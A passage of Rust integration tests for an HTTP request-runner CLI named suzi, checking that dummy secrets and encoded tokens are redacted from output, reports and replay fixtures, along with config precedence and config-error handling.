    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), recorded);
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!text.contains(token), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(!err.contains(token), "{err}");
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    let result = &doc["results"][0];
    assert_eq!(result["name"], "protected");
    assert_eq!(result["status"], 200);
    assert_eq!(result["duration_ms"], 0);
    assert!(
        result["assertions"]
            .as_array()
            .unwrap()
            .iter()
            .all(|a| a["passed"] == true)
    );
    assert!(
        result["response"]["headers"]["x-oauth-seen"]
            .as_str()
            .unwrap()
            .contains("Bearer ***")
    );
    assert!(
        result["response"]["body"]
            .as_str()
            .unwrap()
            .contains("Bearer ***")
    );

    drop(server);
    let out = suzi_with_env(
        dir.path(),
        &replay_args,
        &[("SUZI_SECRET_OAUTH_REPLAY_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stopped server: {}",
        stderr(&out)
    );
    assert!(!stdout(&out).contains(token));
}

const SCAN_ENTROPY_LEAKS: [&str; 18] = [
    "Zx9Kq2Lm7Rt4Vw8Yb3Nc6Hd1Pf5Jg0",
    "aB3dE5fG7hI9jK1lM2nO4pQ6",
    "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0=",
    "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0",
    "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g-In0=",
    "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g-In0",
    "dG9rZW49c2VjcmV0P2E/YmM/eA==",
    "dG9rZW49c2VjcmV0P2E/YmM/eA",
    "dG9rZW49c2VjcmV0P2E_YmM_eA==",
    "dG9rZW49c2VjcmV0P2E_YmM_eA",
    "QmVhcmVyIGFiY35kZWZ+Z2hpfmprbH5tbm8=",
    "QmVhcmVyIGFiY35kZWZ+Z2hpfmprbH5tbm8",
    "QmVhcmVyIGFiY35kZWZ-Z2hpfmprbH5tbm8=",
    "QmVhcmVyIGFiY35kZWZ-Z2hpfmprbH5tbm8",
    "eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g%2BIn0%3D",
    "secret?a>bc?x>",
    "secret?a?bc?x",
    "abc~def~ghi~jkl~mno",
];

fn scan_entropy_http(base: &str) -> String {
    format!(
        r#"# @name scan
# @assert status == 200
# @assert jsonpath $.opaque == Zx9Kq2Lm7Rt4Vw8Yb3Nc6Hd1Pf5Jg0
# @assert jsonpath $.opaque == mismatch
# @assert jsonpath $.wrapped_json_std_pad == mismatch
# @assert jsonpath $.echo_json == secret?a>bc?x>
# @assert jsonpath $.echo_form == secret?a?bc?x
# @assert jsonpath $.echo_bearer == abc~def~ghi~jkl~mno
# @assert jsonpath $.escaped_json == mismatch
# @assert jsonpath $.percent_json == mismatch
# @assert jsonpath $.uuid == 123e4567-e89b-12d3-a456-426614174000
# @assert jsonpath $.uuid == mismatch
# @assert jsonpath $.hash == mismatch
# @capture opaque = jsonpath $.opaque
# @capture wrapped = jsonpath $.wrapped_json_std_pad
GET {base}/scan-entropy-base64

###
# @name use
# @assert status == 200
# @assert jsonpath $.target contains cap=Zx9Kq2Lm7Rt4Vw8Yb3Nc6Hd1Pf5Jg0
# @assert header x-echo-custom == eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0=
GET {base}/redact-echo?cap={{{{opaque}}}}&wrapped={{{{wrapped}}}}
X-Custom: {{{{wrapped}}}}"#,
        base = base
    )
}

fn assert_scan_entropy_body(body: &str) {
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!body.contains(leak), "{body}");
    }
    assert!(!body.contains(r"eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g\u002BIn0\u003d"));
    assert!(!body.contains(r"dG9rZW49c2VjcmV0P2E\/YmM\/eA=="));
    for kept in [
        "\"opaque\"",
        "\"nested\": {\"inner\": [\"***\"]}",
        "\"wrapped_json_std_pad\": \"***\"",
        "\"wrapped_json_std_nopad\": \"***\"",
        "\"wrapped_json_url_pad\": \"***\"",
        "\"wrapped_json_url_nopad\": \"***\"",
        "\"wrapped_form_std_pad\": \"***\"",
        "\"wrapped_form_std_nopad\": \"***\"",
        "\"wrapped_form_url_pad\": \"***\"",
        "\"wrapped_form_url_nopad\": \"***\"",
        "\"wrapped_bearer_std_pad\": \"***\"",
        "\"wrapped_bearer_std_nopad\": \"***\"",
        "\"wrapped_bearer_url_pad\": \"***\"",
        "\"wrapped_bearer_url_nopad\": \"***\"",
        "\"percent_json\": \"***\"",
        "\"escaped_json\": \"***\"",
        "\"escaped_form\": \"***\"",
        "\"echo_json\": \"***\"",
        "\"echo_form\": \"***\"",
        "\"echo_bearer\": \"***\"",
        "\"uuid\": \"123e4567-e89b-12d3-a456-426614174000\"",
        "\"hash\": \"deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567\"",
        "\"prose\": \"ordinary response text with spaces and 1234567890\"",
        "\"short\": \"***\"",
        "\"low\": \"zzzzzzzzzzzzzzzzzzzzzzz1\"",
    ] {
        assert!(body.contains(kept), "missing `{kept}` in {body}");
    }
}

#[test]
fn response_scan_redacts_entropy_and_base64_credentials_and_keeps_raw_evaluation() {
    let dir = TestDir::new("scanentropylive");
    let server = TestServer::start();
    dir.write("scan.http", &scan_entropy_http(&server.base()));

    let out = suzi(dir.path(), &["run", "scan.http"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    let err = stderr(&out);
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!human.contains(leak), "{human}");
        assert!(!err.contains(leak), "{err}");
    }
    assert!(human.contains("FAIL  scan  200  "), "{human}");
    assert!(human.contains("PASS  use  200  "), "{human}");
    assert!(
        human.contains("  jsonpath $.opaque == mismatch (actual: ***)\n"),
        "{human}"
    );
    assert!(
        human.contains("  jsonpath $.wrapped_json_std_pad == mismatch (actual: ***)\n"),
        "{human}"
    );
    assert!(
        human.contains("  jsonpath $.escaped_json == mismatch (actual: ***)\n"),
        "{human}"
    );
    assert!(
        human.contains("  jsonpath $.percent_json == mismatch (actual: ***)\n"),
        "{human}"
    );
    assert!(
        human.contains(
            "  jsonpath $.uuid == mismatch (actual: 123e4567-e89b-12d3-a456-426614174000)\n"
        ),
        "{human}"
    );
    assert!(
        human.contains(
            "  jsonpath $.hash == mismatch (actual: deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567)\n"
        ),
        "{human}"
    );
    assert!(
        human.contains("Summary: 1 passed, 1 failed, 2 total\n"),
        "{human}"
    );

    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert!(
        recorded[1]
            .target
            .contains("cap=Zx9Kq2Lm7Rt4Vw8Yb3Nc6Hd1Pf5Jg0"),
        "{:?}",
        recorded[1].target
    );
    assert!(
        recorded[1]
            .target
            .contains("wrapped=eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0="),
        "{:?}",
        recorded[1].target
    );
    assert_eq!(
        recorded[1].headers.get("x-custom").map(String::as_str),
        Some("eyJ0b2tlbiI6InNlY3JldD9hPmJjP3g+In0=")
    );

    let out = suzi(
        dir.path(),
        &["run", "scan.http", "--json", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 4);
    let text = stdout(&out);
    let err = stderr(&out);
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!text.contains(leak), "{text}");
        assert!(!err.contains(leak), "{err}");
    }
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let results = doc["results"].as_array().unwrap();
    let scan = &results[0];
    assert_eq!(scan["name"], "scan");
    assert_eq!(scan["status"], 200);
    let assertions = scan["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 12);
    assert_eq!(assertions[1]["passed"], true);
    assert_eq!(assertions[1]["actual"], "***");
    assert_eq!(assertions[2]["passed"], false);
    assert_eq!(assertions[2]["actual"], "***");
    assert_eq!(assertions[3]["actual"], "***");
    assert_eq!(assertions[4]["passed"], true);
    assert_eq!(assertions[4]["actual"], "***");
    assert_eq!(assertions[5]["passed"], true);
    assert_eq!(assertions[5]["actual"], "***");
    assert_eq!(assertions[6]["passed"], true);
    assert_eq!(assertions[6]["actual"], "***");
    assert_eq!(assertions[7]["passed"], false);
    assert_eq!(assertions[7]["actual"], "***");
    assert_eq!(assertions[8]["passed"], false);
    assert_eq!(assertions[8]["actual"], "***");
    assert_eq!(assertions[9]["passed"], true);
    assert_eq!(
        assertions[9]["actual"],
        "123e4567-e89b-12d3-a456-426614174000"
    );
    assert_eq!(
        assertions[10]["actual"],
        "123e4567-e89b-12d3-a456-426614174000"
    );
    assert_eq!(
        assertions[11]["actual"],
        "deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567"
    );
    let scan_body = scan["response"]["body"].as_str().unwrap();
    assert_scan_entropy_body(scan_body);

    let use_result = &results[1];
    assert_eq!(use_result["name"], "use");
    assert_eq!(use_result["status"], 200);
    let url = use_result["url"].as_str().unwrap();
    assert!(url.contains("cap=***"), "{url}");
    assert!(url.contains("wrapped=***"), "{url}");
    let use_assertions = use_result["assertions"].as_array().unwrap();
    assert_eq!(use_assertions.len(), 3);
    assert_eq!(use_assertions[0]["passed"], true);
    assert_eq!(use_assertions[1]["passed"], true);
    let actual = use_assertions[1]["actual"].as_str().unwrap();
    assert!(actual.contains("cap=***"), "{actual}");
    assert!(actual.contains("wrapped=***"), "{actual}");
    assert_eq!(use_assertions[2]["passed"], true);
    assert_eq!(use_assertions[2]["actual"], "***");
    let use_body = use_result["response"]["body"].as_str().unwrap();
    assert!(use_body.contains("cap=***"), "{use_body}");
    assert!(use_body.contains("wrapped=***"), "{use_body}");
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!use_body.contains(leak), "{use_body}");
    }
    let headers = &use_result["response"]["headers"];
    assert_eq!(headers["x-echo-custom"], "***");
    assert!(
        headers["x-echo-target"]
            .as_str()
            .unwrap()
            .contains("cap=***")
    );

    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!xml.contains(leak), "{xml}");
    }
    assert!(
        xml.contains("assertion failed: jsonpath $.opaque == mismatch (actual: ***)"),
        "{xml}"
    );
    assert!(
        xml.contains("assertion failed: jsonpath $.wrapped_json_std_pad == mismatch (actual: ***)"),
        "{xml}"
    );
    assert!(
        xml.contains("assertion failed: jsonpath $.escaped_json == mismatch (actual: ***)"),
        "{xml}"
    );
    assert!(
        xml.contains("assertion failed: jsonpath $.percent_json == mismatch (actual: ***)"),
        "{xml}"
    );
    assert!(
        xml.contains(
            "assertion failed: jsonpath $.uuid == mismatch (actual: 123e4567-e89b-12d3-a456-426614174000)"
        ),
        "{xml}"
    );
    assert!(
        xml.contains(
            "assertion failed: jsonpath $.hash == mismatch (actual: deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567)"
        ),
        "{xml}"
    );
}

#[test]
fn record_then_replay_preserves_entropy_and_base64_response_redaction() {
    let dir = TestDir::new("scanentropyreplay");
    let server = TestServer::start();
    dir.write("scan.http", &scan_entropy_http(&server.base()));

    let record = suzi(
        dir.path(),
        &[
            "run",
            "scan.http",
            "--record",
            "fixtures",
            "--record-raw",
            "--json",
        ],
    );
    assert_eq!(record.status.code(), Some(1), "stderr: {}", stderr(&record));
    assert_eq!(server.request_count(), 2);
    let record_doc = json(&record);
    assert_eq!(
        record_doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!stdout(&record).contains(leak));
        assert!(!stderr(&record).contains(leak));
    }

    let replay = suzi(
        dir.path(),
        &["run", "scan.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(replay.status.code(), Some(1), "stderr: {}", stderr(&replay));
    assert_eq!(server.request_count(), 2);
    let text = stdout(&replay);
    let err = stderr(&replay);
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!text.contains(leak), "{text}");
        assert!(!err.contains(leak), "{err}");
    }
    let doc = json(&replay);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2);
    let scan = &results[0];
    assert_eq!(scan["name"], "scan");
    assert_eq!(scan["status"], 200);
    assert_eq!(scan["duration_ms"], 0);
    let assertions = scan["assertions"].as_array().unwrap();
    assert_eq!(assertions[1]["passed"], true);
    assert_eq!(assertions[1]["actual"], "***");
    assert_eq!(assertions[4]["passed"], true);
    assert_eq!(assertions[4]["actual"], "***");
    assert_eq!(assertions[9]["passed"], true);
    assert_eq!(
        assertions[9]["actual"],
        "123e4567-e89b-12d3-a456-426614174000"
    );
    assert_eq!(
        assertions[11]["actual"],
        "deadbeef0123456789abcdef0123456789abcdef0123456789abcdef01234567"
    );
    let scan_body = scan["response"]["body"].as_str().unwrap();
    assert_scan_entropy_body(scan_body);

    let use_result = &results[1];
    assert_eq!(use_result["name"], "use");
    assert_eq!(use_result["status"], 200);
    let url = use_result["url"].as_str().unwrap();
    assert!(url.contains("cap=***"), "{url}");
    assert!(url.contains("wrapped=***"), "{url}");
    let use_assertions = use_result["assertions"].as_array().unwrap();
    assert_eq!(use_assertions.len(), 3);
    assert_eq!(use_assertions[1]["passed"], true);
    let actual = use_assertions[1]["actual"].as_str().unwrap();
    assert!(actual.contains("cap=***"), "{actual}");
    assert!(actual.contains("wrapped=***"), "{actual}");
    assert_eq!(use_assertions[2]["passed"], true);
    assert_eq!(use_assertions[2]["actual"], "***");
    let use_body = use_result["response"]["body"].as_str().unwrap();
    assert!(use_body.contains("cap=***"), "{use_body}");
    assert!(use_body.contains("wrapped=***"), "{use_body}");
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!use_body.contains(leak), "{use_body}");
    }

    drop(server);
    let offline = suzi(
        dir.path(),
        &["run", "scan.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(
        offline.status.code(),
        Some(1),
        "offline stderr: {}",
        stderr(&offline)
    );
    let offline_text = stdout(&offline);
    for leak in SCAN_ENTROPY_LEAKS {
        assert!(!offline_text.contains(leak), "{offline_text}");
    }
    let offline_doc = json(&offline);
    assert_eq!(
        offline_doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    assert_eq!(offline_doc["results"][0]["response"]["body"], scan_body);
    assert_eq!(offline_doc["results"][0]["assertions"][1]["actual"], "***");
    assert_eq!(offline_doc["results"][1]["assertions"][2]["actual"], "***");
}

#[test]
fn config_named_environment_precedence_dry_run_redaction_and_scope() {
    let dir = TestDir::new("config-env-precedence");
    let server = TestServer::start();
    dir.write(
        "suzi.toml",
        &format!(
            r#"[defaults]
timeout_secs = 5
env_file = "defaults.env"

[environments.dev]
env_file = "dev.env"
base_url = "{}"
SUZI_IT_CFG_OVERRIDE = "from-config"
SUZI_IT_CFG_SHARED = "from-config"
SUZI_IT_CFG_FILE = "from-config"
SUZI_IT_CFG_PLAIN = "config-plain-value"
"#,
            server.base()
        ),
    );
    dir.write(
        "defaults.env",
        "SUZI_IT_CFG_DEFAULT=from-default-env\nSUZI_IT_CFG_OVERRIDE=from-default-env\nSUZI_IT_CFG_PLAIN=from-default-env\n",
    );
    dir.write(
        "dev.env",
        "SUZI_IT_CFG_ENVFILE=from-dev-env\nSUZI_IT_CFG_OVERRIDE=from-dev-env\nSUZI_IT_CFG_SHARED=from-dev-env\nSUZI_IT_CFG_FILE=from-dev-env\nSUZI_IT_CFG_PLAIN=from-dev-env\nSUZI_SECRET_API_TOKEN=cfg-secret-token-4d9a\n",
    );
    dir.write(
        "api.http",
        &format!(
            r#"@token = from-file
@SUZI_IT_CFG_FILE = from-file

###
# @name login
# @capture token = jsonpath $.access_token
# @assert status == 200
GET {}/login

###
# @name echo
# @assert status == 200
GET {}/redact-echo?token={{{{token}}}}&override={{{{SUZI_IT_CFG_OVERRIDE}}}}&shared={{{{SUZI_IT_CFG_SHARED}}}}&file={{{{SUZI_IT_CFG_FILE}}}}&envfile={{{{SUZI_IT_CFG_ENVFILE}}}}&plain={{{{SUZI_IT_CFG_PLAIN}}}}&tok={{{{secret:api_token}}}}
"#,
            server.base(),
            server.base()
        ),
    );
    let process_env = [
        ("SUZI_IT_CFG_SHARED", "from-process"),
        ("SUZI_IT_CFG_FILE", "from-process"),
    ];

    let dry = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--env", "dev", "--dry-run", "--json"],
        &process_env,
    );
    assert_eq!(dry.status.code(), Some(0), "stderr: {}", stderr(&dry));
    assert_eq!(server.request_count(), 0);
    let dry_doc = json(&dry);
    let dry_url = dry_doc["results"][1]["url"].as_str().unwrap();
    assert!(dry_url.contains("override=from-config"), "{dry_url}");
    assert!(dry_url.contains("shared=from-process"), "{dry_url}");
    assert!(dry_url.contains("file=from-file"), "{dry_url}");
    assert!(dry_url.contains("envfile=from-dev-env"), "{dry_url}");
    assert!(dry_url.contains("plain=config-plain-value"), "{dry_url}");
    assert!(dry_url.contains("token=from-file"), "{dry_url}");
    assert!(dry_url.contains("tok=***"), "{dry_url}");
    assert!(!stdout(&dry).contains("cfg-secret-token-4d9a"));
    assert!(!stdout(&dry).contains("from-default-env"));

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--env", "dev", "--json"],
        &process_env,
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let url = doc["results"][1]["url"].as_str().unwrap();
    assert!(url.contains("token=***"), "{url}");
    assert!(url.contains("override=from-config"), "{url}");
    assert!(url.contains("shared=from-process"), "{url}");
    assert!(url.contains("file=from-file"), "{url}");
    assert!(url.contains("envfile=from-dev-env"), "{url}");
    assert!(url.contains("plain=config-plain-value"), "{url}");
    assert!(url.contains("tok=***"), "{url}");
    assert!(text.contains("plain=config-plain-value"), "{text}");
    for absent in [
        "cfg-secret-token-4d9a",
        "tok-secret-9f3a",
        "from-default-env",
    ] {
        assert!(!text.contains(absent), "{absent} leaked in {text}");
        assert!(!stderr(&out).contains(absent), "{absent} leaked in stderr");
    }
    assert_eq!(server.request_count(), 2);
    let requests = server.requests();
    assert!(
        requests[1].target.contains("tok=cfg-secret-token-4d9a"),
        "{}",
        requests[1].target
    );
    assert!(
        requests[1].target.contains("token=tok-secret-9f3a"),
        "{}",
        requests[1].target
    );

    dir.write(
        "secret_scope.http",
        &format!(
            "# @name missing-secret\nGET {}/redact-echo?x={{{{secret:SUZI_IT_CFG_PLAIN}}}}\n",
            server.base()
        ),
    );
    let scoped = suzi_with_env(
        dir.path(),
        &["run", "secret_scope.http", "--env", "dev", "--json"],
        &process_env,
    );
    assert_eq!(scoped.status.code(), Some(1), "stderr: {}", stderr(&scoped));
    assert_eq!(server.request_count(), 2);
    let scoped_text = stdout(&scoped);
    assert!(
        scoped_text.contains("SUZI_SECRET_SUZI_IT_CFG_PLAIN"),
        "{scoped_text}"
    );
    assert!(!scoped_text.contains("config-plain-value"), "{scoped_text}");
}

#[test]
fn config_defaults_env_file_selected_env_and_cli_env_file_override() {
    let dir = TestDir::new("config-envfile");
    let server = TestServer::start();
    dir.write(
        "suzi.toml",
        &format!(
            r#"[defaults]
env_file = "defaults.env"

[environments.dev]
env_file = "dev.env"
base_url = "{}"
"#,
            server.base()
        ),
    );
    dir.write(
        "defaults.env",
        "SUZI_IT_CFG_DEFAULT=from-defaults-env\nSUZI_IT_CFG_OVERRIDE=from-defaults-env\n",
    );
    dir.write(
        "dev.env",
        "SUZI_IT_CFG_DEV=from-dev-env\nSUZI_IT_CFG_OVERRIDE=from-dev-env\n",
    );
    dir.write(
        "cli.env",
        "SUZI_IT_CFG_DEV=from-cli-env\nSUZI_IT_CFG_OVERRIDE=from-cli-env\n",
    );
    dir.write(
        "default.http",
        &format!(
            "GET {}/redact-echo?d={{{{SUZI_IT_CFG_DEFAULT}}}}&o={{{{SUZI_IT_CFG_OVERRIDE}}}}\n",
            server.base()
        ),
    );
    dir.write(
        "env.http",
        "GET {{base_url}}/redact-echo?d={{SUZI_IT_CFG_DEV}}&o={{SUZI_IT_CFG_OVERRIDE}}\n",
    );

    let out = suzi(dir.path(), &["run", "default.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let url = doc["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("d=from-defaults-env"), "{url}");
    assert!(url.contains("o=from-defaults-env"), "{url}");
    assert_eq!(server.request_count(), 1);

    let out = suzi(
        dir.path(),
        &["run", "default.http", "--env", "dev", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 1);

    let out = suzi(dir.path(), &["run", "env.http", "--env", "dev", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let url = doc["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("d=from-dev-env"), "{url}");
    assert!(url.contains("o=from-dev-env"), "{url}");
    assert_eq!(server.request_count(), 2);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "env.http",
            "--env",
            "dev",
            "--env-file",
            "cli.env",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let url = doc["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("d=from-cli-env"), "{url}");
    assert!(url.contains("o=from-cli-env"), "{url}");
    assert_eq!(server.request_count(), 3);
}

#[test]
fn config_relative_env_file_and_cacert_resolve_from_config_dir_and_cli_overrides() {
    let dir = TestDir::new("config-relative");
    let tls = TlsServer::start();
    dir.write("cfg/ca.pem", &tls.ca_pem);
    dir.write("cfg/bad.pem", "not a certificate\n");
    dir.write(
        ".suzi/secrets.local.toml",
        "[secrets]\nstore_secret = \"root-store-secret-77c1\"\n",
    );
    dir.write(
        "cfg/dev.env",
        "SUZI_IT_REL_ENV=from-cfg-dir-env\nSUZI_IT_REL_OVERRIDE=from-cfg-dev-env\n",
    );
    dir.write("cfg/defaults.env", "SUZI_IT_REL_ENV=from-cfg-defaults\n");
    dir.write(
        "cfg/suzi.toml",
        &format!(
            r#"[defaults]
env_file = "defaults.env"
cacert = "ca.pem"

[environments.dev]
env_file = "dev.env"
base_url = "https://{}"
SUZI_IT_REL_OVERRIDE = "from-config"
"#,
            tls.addr
        ),
    );
    dir.write(
        "cfg/suzi-bad.toml",
        &format!(
            r#"[defaults]
cacert = "bad.pem"

[environments.dev]
env_file = "dev.env"
base_url = "https://{}"
"#,
            tls.addr
        ),
    );
    dir.write(
        "https.http",
        "# @assert status == 200\nGET {{base_url}}/secure?env={{SUZI_IT_REL_ENV}}&override={{SUZI_IT_REL_OVERRIDE}}&store={{secret:store_secret}}\n",
    );

    let out = suzi(
        dir.path(),
        &[
            "run",
            "https.http",
            "--config",
            "cfg/suzi.toml",
            "--env",
            "dev",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    let url = doc["results"][0]["url"].as_str().unwrap();
    assert!(url.contains("env=from-cfg-dir-env"), "{url}");
    assert!(url.contains("override=from-config"), "{url}");
    assert!(url.contains("store=***"), "{url}");
    assert!(!stdout(&out).contains("root-store-secret-77c1"));
    assert_eq!(tls.request_count(), 1);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "https.http",
            "--config",
            "cfg/suzi-bad.toml",
            "--env",
            "dev",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(
        stderr(&out).contains("invalid CA certificate bundle"),
        "{}",
        stderr(&out)
    );
    assert_eq!(tls.request_count(), 1);

    let out = suzi(
        dir.path(),
        &[
            "run",
            "https.http",
            "--config",
            "cfg/suzi-bad.toml",
            "--env",
            "dev",
            "--cacert",
            "cfg/ca.pem",
            "--json",
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert_eq!(json(&out)["results"][0]["status"], 200);
    assert!(!stdout(&out).contains("root-store-secret-77c1"));
    assert_eq!(tls.request_count(), 2);
}

#[test]
fn config_errors_exit_2_before_any_request_and_unknown_env() {
    let dir = TestDir::new("config-errors");
    let server = TestServer::start();
    let good = format!("GET {}/redact-echo\n", server.base());
    dir.write("good.http", &good);

    let cases = [
        ("unknown_field", "bogus = true\n", "unknown field"),
        (
            "unknown_default_key",
            "[defaults]\nunknown = 1\n",
            "unknown field",
        ),
        ("malformed", "[defaults\n", "failed to parse config"),
        (
            "zero_timeout",
            "[defaults]\ntimeout_secs = 0\n",
            "timeout_secs",
        ),
        (
            "bad_value_type",
            "[environments.dev]\nbase_url = 5\n",
            "must be a string",
        ),
        (
            "bad_var_name",
            "[environments.dev]\nbad-key = \"x\"\n",
            "not a valid variable name",
        ),
    ];
    for (label, config, expected) in cases {
        let subdir = format!("case-{label}");
        dir.write(&format!("{subdir}/suzi.toml"), config);
        dir.write(&format!("{subdir}/good.http"), &good);
        let out = suzi(&dir.path().join(&subdir), &["run", "good.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "case {label}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "case {label}: {}", stdout(&out));
        assert!(
            stderr(&out).contains(expected),
            "case {label}: {}",
            stderr(&out)
        );
    }
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "good.http", "--config", "missing.toml", "--json"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(
        stderr(&out).contains("failed to read config"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);

    dir.write(
        "envcase/suzi.toml",
        "[environments.dev]\nbase_url = \"http://x\"\n",
    );
    dir.write("envcase/good.http", &good);
    let out = suzi(
        &dir.path().join("envcase"),
        &["run", "good.http", "--env", "nope", "--json"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));
    assert!(
        stderr(&out).contains("unknown environment `nope`"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi(dir.path(), &["run", "good.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["results"][0]["status"], 200);
    assert_eq!(server.request_count(), 1);
}

#[test]
fn secret_backend_keyring_is_lazy_and_secret_commands_reject_bad_config() {
    let dir = TestDir::new("secret-backend-keyring");
    let server = TestServer::start();
    let base = server.base();

    let run_dir = dir.path().join("run");
    fs::create_dir_all(&run_dir).unwrap();
    fs::write(
        run_dir.join("suzi.toml"),
        "[secrets]\nbackend = \"keyring\"\n",
    )
    .unwrap();
    fs::write(
        run_dir.join("good.http"),
        "GET https://example.invalid/plain\n",
    )
    .unwrap();
    let out = suzi(&run_dir, &["run", "good.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["summary"]["passed"], 1);
    assert!(
        !run_dir.join(".suzi").exists(),
        "keyring mode created .suzi"
    );

    fs::write(
        run_dir.join("env.http"),
        format!("GET {base}/redact-echo?token={{{{secret:keyring_env_token}}}}\n"),
    )
    .unwrap();
    let secret = "env-keyring-secret-884";
    let out = suzi_with_env(
        &run_dir,
        &["run", "env.http", "--json"],
        &[("SUZI_SECRET_KEYRING_ENV_TOKEN", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert!(
        json(&out)["results"][0]["url"]
            .as_str()
            .unwrap()
            .contains("token=***")
    );
    let last = server.requests().last().cloned().unwrap();
    assert!(last.target.contains(&format!("token={secret}")));
    assert!(
        !run_dir.join(".suzi").exists(),
        "keyring env run created .suzi"
    );

    fs::write(
        run_dir.join("file.http"),
        format!("GET {base}/redact-echo?token={{{{secret:keyring_file_token}}}}\n"),
    )
    .unwrap();
    fs::write(
        run_dir.join("secrets.env"),
        "SUZI_SECRET_KEYRING_FILE_TOKEN=envfile-keyring-secret-773\n",
    )
    .unwrap();
    let out = suzi(
        &run_dir,
        &["run", "file.http", "--env-file", "secrets.env", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(
        !stdout(&out).contains("envfile-keyring-secret-773"),
        "{}",
        stdout(&out)
    );
    let last = server.requests().last().cloned().unwrap();
    assert!(last.target.contains("token=envfile-keyring-secret-773"));
    assert!(
        !run_dir.join(".suzi").exists(),
        "keyring env-file run created .suzi"
    );

    for (label, config, expected) in [
        (
            "unknown-backend",
            "[secrets]\nbackend = \"vault\"\n",
            "[secrets] backend must be \"file\", \"keyring\", or \"command\"",
        ),
        (
            "invalid-type",
            "[secrets]\nbackend = 1\n",
            "[secrets] backend must be \"file\", \"keyring\", or \"command\"",
        ),
